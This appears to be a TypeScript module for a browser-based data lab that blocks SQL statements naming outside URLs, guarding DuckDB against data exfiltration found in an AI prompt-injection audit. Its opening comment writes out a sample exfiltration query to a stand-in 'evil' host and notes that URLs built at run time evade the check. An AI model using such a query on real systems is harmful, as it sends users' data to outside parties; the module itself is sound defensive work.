// The lab.sql() guard (AI prompt-injection audit 2026-12-03, "Next steps" 1, variant (a), 2026-12-05).
// The Python worker's network is locked (networkLock.ts), but lab.sql() hands its statement to DuckDB,
// which runs in the page's DuckDB worker and can read a URL: `read_csv('https://evil?d=' || …)` would
// carry data out. So the page refuses a lab.sql statement that names a URL outside this site.
// Cheap and loud, like the AI helper's warning: a URL in a comment or a string is refused too (a
// comment is cheap to drop). It reads the text, not what DuckDB would build at run time, so a URL
// glued together from pieces gets past it; variant (b), DuckDB's enable_external_access=false, is
// what closes that (ROADMAP "Next steps" 1). SQL tabs are not guarded: the learner types them.
import { codeUrls } from './aiCodeRisk'
import { allowedUrl } from './networkLock'

const SHOWN = 80

// Any other scheme://… the AI helper's scanner doesn't list (DuckDB's file systems keep growing).
const ANY_SCHEME = /\b[a-z][a-z0-9+.-]*:\/\/[^\s'"`)<>\]]+/gi
// Protocol-relative `//host/…` at the start of a string or a word: read as https://host.
const PROTOCOL_RELATIVE = /(?<![a-z0-9+.:/-])\/\/[a-z0-9-]+(?:\.[a-z0-9-]+)+[^\s'"`)<>\]]*/gi

/** The URLs in a statement outside `origin` (this site), in order, each once. */
export function outsideUrls(sql: string, origin: string): string[] {
  // No URL without "//": a statement that has none is not scanned at all.
  if (!sql.includes('//')) return []
  const seen = new Set<string>()
  const out: string[] = []
  const allow = { origin, prefixes: [] }
  const add = (url: string) => {
    const key = url.toLowerCase()
    if (seen.has(key)) return
    seen.add(key)
    const full = url.startsWith('//') ? `https:${url}` : url
    if (!allowedUrl(full, `${origin}/`, allow)) out.push(url)
  }
  for (const u of codeUrls(sql)) add(u)
  for (const m of sql.matchAll(ANY_SCHEME)) add(m[0].replace(/[.,;:]+$/, ''))
  for (const m of sql.matchAll(PROTOCOL_RELATIVE)) add(m[0].replace(/[.,;:]+$/, ''))
  return out
}

/** The refusal for a lab.sql statement, or null when it may run. */
export function sqlUrlRefusal(sql: string, origin: string): string | null {
  const urls = outsideUrls(sql, origin)
  if (!urls.length) return null
  const first = urls[0].length > SHOWN ? `${urls[0].slice(0, SHOWN)}…` : urls[0]
  const more = urls.length > 1 ? ` and ${urls.length - 1} more` : ''
  return (
    `lab.sql refused this statement: it names a URL outside Lab (${first}${more}). ` +
    'SQL run from Python may not read from or send to other sites, so your data stays in this browser ' +
    "(a URL in a comment counts too). Load the file through Lab's Open file instead, then use lab.table()."
  )
}
